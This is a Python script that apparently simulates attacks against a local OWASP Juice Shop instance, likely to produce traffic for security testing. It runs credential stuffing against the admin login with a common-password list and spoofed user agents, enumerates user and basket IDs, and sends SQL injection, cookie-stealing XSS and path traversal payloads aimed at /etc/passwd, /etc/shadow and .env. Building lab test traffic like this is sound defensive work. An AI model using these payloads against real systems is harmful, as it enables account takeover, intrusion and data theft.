import json
import time
import urllib.error
import urllib.parse
import urllib.request

BASE_URL = "http://localhost:3000"

SPOOFED_CHROME_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36"
)


def send_req(path: str, method: str = "GET", data: dict | None = None, headers: dict | None = None) -> int:
    url = f"{BASE_URL}{path}"
    body = json.dumps(data).encode("utf-8") if data is not None else None
    req_headers = {"User-Agent": SPOOFED_CHROME_UA}
    if data is not None:
        req_headers["Content-Type"] = "application/json"
    if headers:
        req_headers.update(headers)

    if not url.startswith(("http://", "https://")):
        raise ValueError(f"Blocked non-HTTP URL scheme: {url}")

    req = urllib.request.Request(url, data=body, headers=req_headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:  # nosec B310 - scheme validated above
            resp.read()
            return resp.status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception:
        return 0


def main():
    print(f"[*] Checking target availability at {BASE_URL}...")
    if send_req("/rest/admin/application-version") == 0:
        print("[!] Juice Shop is not reachable on http://localhost:3000. Run: docker compose -f docker-compose.appsec.yml up -d")
        return

    print("[1/4] Running Spoofed-UA Credential Stuffing (/rest/user/login)...")
    passwords = [
        "admin123", "password", "123456", "qwerty", "letmein",
        "welcome1", "juiceshop", "Summer2026!", "P@ssw0rd", "admin@123",
        "changeme", "iloveyou", "monkey", "dragon", "master",
        "sunshine", "princess", "football", "shadow", "superman",
        "trustno1", "passw0rd", "hunter2", "batman", "access14",
    ]
    for pwd in passwords:
        send_req(
            "/rest/user/login",
            method="POST",
            data={"email": "admin@juice-sh.op", "password": pwd},
        )
        time.sleep(0.08)

    print("[2/4] Running BOLA / IDOR Sequential Enumeration (/api/BasketItems & /api/Users)...")
    for item_id in range(1, 31):
        send_req(f"/api/BasketItems/{item_id}", headers={"User-Agent": "python-requests/2.32.3"})
        time.sleep(0.05)
    for user_id in range(1, 21):
        send_req(f"/api/Users/{user_id}", headers={"User-Agent": "python-requests/2.32.3"})
        time.sleep(0.05)

    print("[3/4] Running SQL Injection & XSS Probes (/rest/products/search)...")
    sqli_xss_payloads = [
        "' OR 1=1--",
        "')) UNION SELECT 1,2,3,4,5,6,7,8,9--",
        "' OR '1'='1' /*",
        "1' AND (SELECT COUNT(*) FROM Users) > 0--",
        "<script>alert(document.cookie)</script>",
        "\"><img src=x onerror=alert(1)>",
        "javascript:alert(1)",
    ]
    for p in sqli_xss_payloads:
        encoded = urllib.parse.quote(p, safe="")
        send_req(f"/rest/products/search?q={encoded}", headers={"User-Agent": "sqlmap/1.8.4#stable"})
        time.sleep(0.1)

    print("[4/4] Running Path Traversal & Sensitive File Discovery...")
    traversal_paths = [
        "/ftp/..%252f..%252f..%252fetc/passwd",
        "/ftp/package.json.bak%2500.md",
        "/../../etc/shadow",
        "/.env",
        "/.git/config",
        "/server-status",
        "/api-docs/swagger.json",
    ]
    for path in traversal_paths:
        send_req(path, headers={"User-Agent": "Mozilla/5.0 (compatible; Nikto/2.5.0)"})
        time.sleep(0.1)

    print("[+] AppSec attack simulation complete.")


if __name__ == "__main__":
    main()